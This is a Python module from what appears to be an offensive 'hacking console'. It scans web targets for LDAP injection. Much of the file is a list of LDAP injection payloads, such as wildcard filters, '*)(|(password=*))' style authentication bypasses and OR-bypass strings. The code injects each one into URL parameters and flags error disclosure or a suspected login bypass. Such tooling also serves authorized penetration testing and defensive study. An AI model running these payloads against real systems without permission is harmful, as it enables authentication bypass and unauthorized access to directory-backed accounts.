# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_ldap_inj.py — NEW FILE. LDAP injection detection.
import urllib.parse
import time
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_ldap_inj",
    "category": "web",
    "description": "LDAP injection — auth bypass + error-based",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "PARAM": "",
    "DELAY": "0.3",
    "EXPAND": "yes",
}
REQUIRED = ["TARGET"]

PAYLOADS = [
    ("*", "wildcard"),
    ("*)(|(password=*))", "auth bypass"),
    ("*)(uid=*))(|(uid=*", "auth bypass"),
    ("admin*", "wildcard auth"),
    ("' || '1'=='1", "OR bypass"),
    ("' || '1'=='1' || '", "OR bypass"),
    ("*)(cn=*", "attribute wildcard"),
    ("*)(objectClass=*", "class wildcard"),
    ("admin)(|(password=*)", "auth bypass complex"),
]

ERROR_MARKERS = [
    "ldap_", "ldapsearch", "invalid dn", "ldap_err",
    "cn=", "ou=", "dc=", "objectclass", "naming context",
]


def _test(client, url, param, payload):
    parsed = urllib.parse.urlparse(url)
    qs = {k: (v[0] if v else "") for k, v in urllib.parse.parse_qs(parsed.query, keep_blank_values=True).items()}
    qs[param] = payload
    base = urllib.parse.urlunparse(parsed._replace(query=""))
    test_url = base + "?" + urllib.parse.urlencode(qs)
    try:
        r = client.get(test_url, timeout=10)
        return r
    except Exception:
        return None


def run(options, findings=None):
    given = options["TARGET"].strip()
    param_opt = options.get("PARAM", "").strip()
    expand = options.get("EXPAND", "yes").lower() == "yes"

    client = get_client(findings.workspace if findings else "default")
    module("LDAP INJECTION")
    info(f"Target: {given}")

    if expand and findings:
        targets = [u for u in findings.expand_targets(given, mode="urls") if "?" in u]
        if not targets:
            targets = [given]
    else:
        targets = [given]

    parsed = urllib.parse.urlparse(targets[0])
    params = [param_opt] if param_opt else list(urllib.parse.parse_qs(parsed.query).keys())
    if not params:
        params = ["username", "user", "email", "search", "query", "filter", "id", "cn", "uid"]
        info(f"no params — trying common: {', '.join(params[:5])}")

    divider()
    info(f"{len(params)} param(s) x {len(PAYLOADS)} payload(s)")

    # baseline
    r0 = client.get(targets[0], timeout=10)
    base_len = len(r0.body) if r0.ok else 0

    hits = 0
    for target in targets[:10]:
        for param in params:
            for payload, kind in PAYLOADS:
                r = _test(client, target, param, payload)
                if not r or not r.ok:
                    continue
                if r.status != 200:
                    continue
                # Check for error disclosure
                low = (r.body or "").lower()
                if any(m in low for m in ERROR_MARKERS):
                    found(f"LDAP error: {param} = {payload!r}")
                    info(f"  error markers found in response")
                    hits += 1
                    if findings:
                        findings.add_vuln({
                            "type": "ldap_error",
                            "url": target,
                            "param": param,
                            "detail": f"payload {payload!r} triggered LDAP error output",
                        }, severity="MEDIUM")
                    break
                # Check for auth bypass — response length significantly different
                if len(r.body) != base_len and len(r.body) > base_len + 200:
                    # maybe logged in
                    if any(w in low for w in ("dashboard", "welcome", "logout", "profile", "account")):
                        found(f"LDAP auth bypass: {param} = {payload!r}")
                        hits += 1
                        if findings:
                            findings.add_vuln({
                                "type": "ldap_auth_bypass",
                                "url": target,
                                "param": param,
                                "detail": f"payload {payload!r} — likely bypassed auth",
                            }, severity="HIGH")
                        break

    divider()
    if hits:
        success(f"LDAP injection — {hits} finding(s)")
    else:
        info("LDAP injection — no detection")
